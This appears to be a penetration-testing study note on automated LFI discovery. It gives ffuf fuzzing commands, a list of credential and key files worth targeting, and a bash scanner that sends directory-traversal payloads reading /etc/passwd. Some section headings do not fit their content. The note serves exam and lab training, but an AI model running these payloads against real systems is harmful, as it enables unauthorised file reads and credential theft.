---
tags:
  - cpts
  - penetration-testing
  - "Automated Scanning & Tools"
date: "{{DATE}}"
status: complete
difficulty: intermediate

# Automated Scanning & Tools

> **🎯 Objective:** Learn to use automated tools and techniques for discovering LFI vulnerabilities and escalating them efficiently across large applications and networks.

---

## 📋 Overview

This section covers the use of automated scanning tools and techniques to discover hidden parameters, perform comprehensive LFI testing, and extract sensitive information from web servers. The focus is on using `ffuf` for parameter discovery and fuzzing, as well as specialized LFI exploitation tools like LFISuite, liffy, and kadimus.

**Key Concepts:**
- Parameter Discovery
- Fuzzing Techniques
- Comprehensive LFI Testing
- Server File Discovery

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance

```bash
# Discover hidden GET parameters
ffuf -w /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
     -u "http://target.com/index.php?FUZZ=test" \
     -mc 200 \
     -fs 0

# Discover POST parameters
ffuf -w burp-parameter-names.txt:FUZZ \
     -X POST \
     -d "FUZZ=test" \
     -u "http://target.com/index.php" \
     -mc 200
```

### Service-Specific Enumeration

```bash
# Comprehensive LFI testing
ffuf -w /opt/useful/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ \
     -u "http://target.com/index.php?file=FUZZ" \
     -mc 200
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Hidden GET/POST parameters discovered | Exposure of sensitive data | High |
| Successful LFI payloads identified | Unauthorized access to system files | Critical |

### Misconfiguration Checklist
- [ ] Hidden parameters not properly sanitized
- [ ] Lack of input validation for file paths
- [ ] Insecure server configurations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Parameter Discovery & Fuzzing
```bash
# Discover hidden GET parameters
ffuf -w /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
     -u "http://target.com/index.php?FUZZ=test" \
     -mc 200 \
     -fs 0

# Discover POST parameters
ffuf -w burp-parameter-names.txt:FUZZ \
     -X POST \
     -d "FUZZ=test" \
     -u "http://target.com/index.php" \
     -mc 200
```

### Attack Vector 2: Comprehensive LFI Testing
```bash
# Test common LFI payloads
ffuf -w /opt/useful/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ \
     -u "http://target.com/index.php?file=FUZZ" \
     -mc 200

# Linux-specific payloads
ffuf -w LFI-gracefulsecurity-linux.txt:FUZZ \
     -u "http://target.com/lfi.php?page=FUZZ" \
     -mc 200
```

### Attack Vector 3: Server File Discovery
```bash
# Apache configurations
ffuf -w apache-configs.txt:FUZZ \
     -u "http://target.com/lfi.php?file=FUZZ"

# PHP configuration discovery
ffuf -w php-configs.txt:FUZZ \
     -u "http://target.com/lfi.php?file=../../../../FUZZ"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use working payload to find and read flag
ffuf -w common-flag-locations.txt:FUZZ \
     -u "http://target.com/index.php?language=FUZZ" \
     -mc 200 -fs 1935
```

### Persistence & Lateral Movement
```bash
# Create custom script for complex testing
cat << 'EOF' > lfi_scanner.sh
#!/bin/bash
TARGET=$1
PARAMS=("file" "page" "include" "path" "dir" "lang" "language")
PAYLOADS=("../../../../etc/passwd" "....//....//etc/passwd" "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd")

for param in "${PARAMS[@]}"; do
    for payload in "${PAYLOADS[@]}"; do
        echo "Testing: $param = $payload"
        curl -s "$TARGET?$param=$payload" | grep -q "root:" && echo "SUCCESS!"
    done
done
EOF
chmod +x lfi_scanner.sh
```

---

## 🗺️ Exam Mental Model

```text
Automated Scanning & Tools
├── Parameter Discovery
│   ├── Hidden GET/POST Parameters
│   └── Fuzzing Techniques
├── Comprehensive LFI Testing
└── Server File Discovery
```

> [!SUCCESS] Automated Scanning Rule of Thumb
> Always use `ffuf` for parameter discovery and fuzzing to identify potential vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Hidden parameters discovered | WAF rules, IDS/IPS signatures | Input validation, path sanitization |
| LFI payloads identified | File integrity monitoring | Secure coding practices |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `ffuf` for comprehensive parameter discovery and fuzzing.
> 2. Test common LFI payloads to identify vulnerabilities.
> 3. Create custom scripts for complex testing scenarios.

---

## 🔗 Related Topics

- [[Parameter Discovery]]
- [[LFI Exploitation]]
- [[Server File Enumeration]]

---

## 🧪 Practice

- [ ] HTB Room: Automated Scanning & Tools
- [ ] CTF Challenge: LFI Vulnerability Hunting
- [ ] Reproduce exploit manually without tools